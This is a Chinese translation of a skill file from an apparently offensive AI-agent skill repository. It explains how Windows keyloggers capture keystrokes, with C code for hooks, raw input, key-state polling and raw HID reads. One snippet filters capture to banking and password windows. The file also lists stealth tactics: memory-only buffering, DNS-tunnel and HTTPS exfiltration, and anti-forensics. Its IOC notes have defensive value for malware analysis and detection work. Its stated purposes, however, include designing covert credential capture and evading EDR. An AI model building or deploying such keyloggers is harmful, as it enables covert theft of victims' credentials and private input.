---
name: keylogger-arch
title: 键盘记录器架构
description: 用于设计或分析击键/输入捕获时——SetWindowsHookEx、原始输入设备、基于 ETW 的捕获、内核驱动、隐蔽技术及其 IOC
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, keylogger-arch]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/keylogger-arch/SKILL.md
license: MIT
author: hypnguyen1209
---

# 键盘记录器架构

## 使用场景

- 理解红队植入体的输入捕获机制
- 分析恶意软件的键盘记录能力
- 针对输入监控的 EDR 规避研究
- 设计隐蔽的凭据捕获

## 方法 1：SetWindowsHookEx（WH_KEYBOARD_LL）

### 工作原理

```c
// 安装全局低级键盘钩子
HHOOK hHook = SetWindowsHookEx(WH_KEYBOARD_LL, LowLevelKeyboardProc, hInstance, 0);

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT *kb = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            LogKey(kb->vkCode);
        }
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

// 必须泵送消息——没有消息循环钩子不会触发
MSG msg;
while (GetMessage(&msg, NULL, 0, 0)) {
    TranslateMessage(&msg);
    DispatchMessage(&msg);
}
```

### 内部机制

1. `SetWindowsHookEx` → win32k.sys 中的 `NtUserSetWindowsHookEx`
2. 内核创建 HOOK 结构，插入到全局钩子链的头部
3. **低级钩子（WH_KEYBOARD_LL）**：不进行 DLL 注入——事件通过内部消息投递给安装钩子的进程
4. **常规钩子（WH_KEYBOARD）**：通过 APC 将 DLL 注入每个目标进程

### IOC
- 钩子项可在 WinDbg 的 `!hook` 命令中看到
- 安装钩子的线程必须泵送消息（可通过消息队列痕迹检测）
- 若为常规钩子：每个被挂钩进程中都有映射的 DLL（VAD 痕迹）
- EDR 可以挂钩 `user32!SetWindowsHookEx` 来检测安装行为

## 方法 2：RegisterRawInputDevices

### 工作原理

```c
// 注册原始键盘输入——无钩子链、无 DLL 注入
RAWINPUTDEVICE rid;
rid.usUsagePage = 0x01;  // 通用桌面
rid.usUsage = 0x06;      // 键盘
rid.dwFlags = RIDEV_INPUTSINK;  // 即使不在前台也接收输入
rid.hwndTarget = hWnd;   // 仅消息窗口

RegisterRawInputDevices(&rid, 1, sizeof(rid));

// 在窗口过程中：
case WM_INPUT: {
    RAWINPUT raw;
    UINT size = sizeof(raw);
    GetRawInputData((HRAWINPUT)lParam, RID_INPUT, &raw, &size, sizeof(RAWINPUTHEADER));
    if (raw.header.dwType == RIM_TYPEKEYBOARD) {
        LogKey(raw.data.keyboard.VKey);
    }
}
```

### 相比钩子的优势
- 不会出现在 `!hook` 列表中
- 无跨进程 DLL 映射
- 对多数 EDR 的"钩子链"传感器不可见
- 不依赖 `CallNextHookEx` 链

### IOC
- **来自内核的 ETW 事件**（win32kfull.sys）：`EtwTraceAuditApiRegisterRawInputDevices`
  - 包含 PID、TID、UsagePage、Usage、Flags
  - 通道默认开启，不打内核补丁就无法禁用
  - **这是最强的 IOC**——不要低估它
- 进程必须拥有窗口站和桌面
- 进程必须持续泵送消息

## 方法 3：GetAsyncKeyState 轮询

```c
// 简单但 CPU 密集——轮询每个按键状态
while (true) {
    for (int key = 0; key < 256; key++) {
        if (GetAsyncKeyState(key) & 0x0001) {  // 自上次检查以来按键被按下
            LogKey(key);
        }
    }
    Sleep(10);  // 降低 CPU 占用
}
```

### IOC
- 轮询循环导致高 CPU 占用
- 可通过 API 调用频率监控检测
- 无内核级痕迹
- 隐蔽性最差但实现最简单

## 方法 4：DirectInput / 原始 HID 设备

```c
// 直接打开键盘设备（需要管理员权限）
HANDLE hKeyboard = CreateFile(L"\\\\?\\HID#VID_xxxx&PID_xxxx",
    GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_FLAG_OVERLAPPED, NULL);

// 直接读取 HID 报告——完全绕过 win32k
ReadFile(hKeyboard, buffer, sizeof(buffer), &bytesRead, &overlapped);
// 解析 HID 键盘报告（8 字节：修饰键 + 保留 + 6 个键码）
```

### IOC
- 需要管理员/SYSTEM 权限
- 在键盘设备上产生 IRP_MJ_READ 遥测
- 绕过所有用户态监控
- 可被内核态 ETW 或微过滤器检测

## 方法 5：基于 ETW 的捕获（防御技术转为攻击）

```c
// 订阅 Microsoft-Windows-USB-UCX 或 HID ETW 提供程序
// 捕获原始 USB HID 事件，包括击键
// 需要管理员权限，但留下的痕迹极少

// 提供程序：Microsoft-Windows-USB-USBHUB3
// 事件包含原始 USB 传输数据，包括 HID 报告
```

## 窗口标题捕获（上下文过滤）

### GetWindowTextA / GetForegroundWindow
```c
// 捕获哪个应用接收击键
HWND fg = GetForegroundWindow();
char title[256];
GetWindowTextA(fg, title, sizeof(title));
// 过滤：仅当标题包含 "login"、"bank"、"password" 时记录
```

### 更隐蔽：NtUserInternalGetWindowText
```c
// 更底层，被 EDR 挂钩较少
// 定义在 win32u.dll 中，系统调用进入 win32kfull.sys
typedef BOOL (WINAPI *pNtUserInternalGetWindowText)(HWND, LPWSTR, INT);
pNtUserInternalGetWindowText fn = GetProcAddress(GetModuleHandleA("win32u.dll"), "NtUserInternalGetWindowText");
WCHAR title[256];
fn(hWnd, title, 256);
```

## 隐蔽技术

### 仅内存运行
- 从不将击键写入磁盘
- 在加密内存中缓冲，定期外带
- 使用休眠掩蔽在空闲期间加密缓冲区

### 外带方法
- DNS 隧道（将击键编码到子域查询中）
- 向看起来合法的端点发送 HTTPS POST
- 附加到合法应用流量中（捎带）
- 存储在注册表/ADS 中，另行取回

### 反取证
- 使用会话密钥加密击键缓冲区
- 外带后覆写缓冲区
- 磁盘上无持久化痕迹
- 将进程名与合法软件混合

## 检测对比

| 方法 | 隐蔽性 | 权限 | 主要 IOC |
|--------|---------|-----------|-------------|
| SetWindowsHookEx（低级） | 低 | 用户 | 钩子链、消息泵 |
| SetWindowsHookEx（常规） | 极低 | 用户 | 每个进程中的 DLL |
| RegisterRawInputDevices | 中 | 用户 | ETW 内核事件 |
| GetAsyncKeyState | 低 | 用户 | CPU 占用、API 频率 |
| 直接 HID 设备 | 高 | 管理员 | IRP 遥测 |
| 基于 ETW | 高 | 管理员 | 提供程序订阅 |
| 内核驱动 | 极高 | 管理员/SYSTEM | 驱动加载事件 |

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/keylogger-arch/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
